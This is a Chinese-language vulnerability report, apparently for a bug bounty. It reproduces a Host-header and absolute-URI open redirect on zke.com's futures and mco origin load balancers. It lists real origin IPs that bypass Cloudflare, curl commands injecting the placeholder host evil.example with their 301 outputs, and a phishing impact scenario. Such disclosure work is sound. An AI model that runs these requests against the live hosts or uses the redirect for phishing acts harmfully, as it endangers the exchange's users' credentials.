# zke.com futures/mco 源站 ALB：Host / 绝对URI authority → 301 外部 Location（开放重定向）

## 前置条件

- 能**直连源站 ALB**并自定义 Host 头，或能发送 HTTP 绝对形式请求行（absolute-form request-target）。
- 零凭据、零会话。
- 本机有系统代理 / TUN 时必须 `--noproxy '*'`；否则请求落在 Cloudflare 边缘，Host 被钉死，看不到本文现象（典型假阴性）。
- 源站 ALB（实测）：
  - futures.zke.com → `13.158.200.110` / `52.199.216.61`
  - mco.zke.com     → `13.113.110.183` / `176.34.40.218`
- 指纹：`server: webserver`（后端 Go），无 `cf-ray`，HTTP/2 或 HTTP/1.1 均可。

## 变量

```bash
ORIGIN=13.158.200.110        # futures；mco 用 13.113.110.183 等
HOST=futures.zke.com         # SNI / URL 里的域名
EV=evil.example              # 保留域占位，勿指向真实第三方
R="--resolve $HOST:443:$ORIGIN"
C="curl -sS --noproxy '*' --path-as-is $R"
```

## ① 基线（确认源站可达、Host 正常）

```bash
$C -D - -o /dev/null "https://$HOST/en_US/zkx24983host"
```
实测：`HTTP/2 200`、`content-length: 17157`（futures SPA）。mco 同路径为 21755 字节。

## ② 核心判据：Host 头被原样拼进 301 Location

```bash
$C -D - -o /dev/null -H "Host: $EV" "https://$HOST/en_US/zkx24983host"
```
实测（两套 ALB 均成立）：

```http
HTTP/2 301
location: https://www.evil.example/en_US/zkx24983host
content-length: 166
server: webserver
```

要点：ALB 对**未被识别的主机名不做任何校验**，直接生成 `https://www.<Host>/<原样 path?query>` 的 301（注意前面会加 `www.`）。原 path 与 query 逐字保留。

## ③ 另一触发面：HTTP 绝对形式请求行的 authority

`--resolve` 保证 TLS/SNI 仍指向 zke，但请求行里写绝对 URI，authority 会被当成目标主机：

```bash
$C -D - -o /dev/null --request-target "http://$EV/zkxC" "https://$HOST/"
$C -D - -o /dev/null --request-target "https://$EV/zkx24983i?a=1" "https://$HOST/"
```
实测：

```http
HTTP/2 301
location: https://www.evil.example/zkxC
```
```http
HTTP/2 301
location: https://www.evil.example/zkx24983i?a=1
```

→ 与 Host 头注入命中同一个 handler，query 也原样带出。

## ④ 阴性对照（必须做，排除「路径本身就会 301」）

| 变体 | 结果 | 说明 |
|---|---|---|
| Host: futures.zke.com（正常） | 200 SPA | 外部 Location 只在 Host/authority 被换时出现 |
| path `//evil.example/...` | `https://futures.zke.com//evil.example/...` | 被拼在固定前缀后，不能逃逸主机 |
| path `%2F%2Fevil.example`、`%5Cevil.example`、`@evil.example` | 同上 | 均无效 |
| `X-Forwarded-Host` / `X-Original-URL` / `X-Rewrite-URL` / `Forwarded` | 无变化 | 只有 Host 与请求行 authority 生效 |
| `%0d%0a` 投 path/query | 响应头无新增行 | 不存在 CRLF 响应拆分 |

## 判据小结

成立需同时满足：
1. 正常 Host → 非外部跳转（200/内部跳转）；
2. 换 Host 或 authority → `301` 且 `Location` 的 scheme=https、**主机 == 注入值**、原 path+query 原样跟随；
3. 至少两套独立入口（futures / mco）复现，排除单实例配置错误。

只有 2 成立、1 不成立 = 站点自身跳转；只有 path 变体命中 = 非 Host 注入。

## 失败常见原因

- 未加 `--noproxy '*'`：落在 Cloudflare，Host 被边缘覆盖，回 200/403/挑战页。
- 用 `--connect-to` 或只改 DNS 而未用 `--resolve`：SNI 与 URL 不一致，证书错位或被 vhost 路由到别处。
- Host 填了带端口/大写/末尾点等变体而 ALB 规则不同：先用纯小写域名确认基线。
- 目标已加 Host 白名单：则本条不成立（视为已修复）。

## 影响与分级

- 任何能向源站投递自定义 Host 的通道都可把受害者 301 到任意外部站点：直连源站 IP、与 zke 共用该 ALB 的第三方域名、可控制 Host 的上游代理/CDN。
- 典型利用：钓鱼跳板 —— 从受信任的交易所域名（或共用 ALB 的域名）起步跳到伪造登录页，收集口令与 2FA。
- 经 Cloudflare 的普通浏览器链接 Host 被钉死为 zke 域，**无法直接从公网 URL 触发**，故定为 medium 而非 high。

## 同族参考

- `zke-origin-ingress-direct-13.113.110.183-bypass-cloudflare-w`：同族源站直连 / CF 绕过，其中 13.113.110.183:80 的 `Host: evil.com → Location: https://www.evil.com/...` 只作为附带观察记录；本条为开放重定向专项，补充 futures 另一套 ALB（13.158.200.110 / 52.199.216.61）、绝对URI 触发面与完整阴性对照。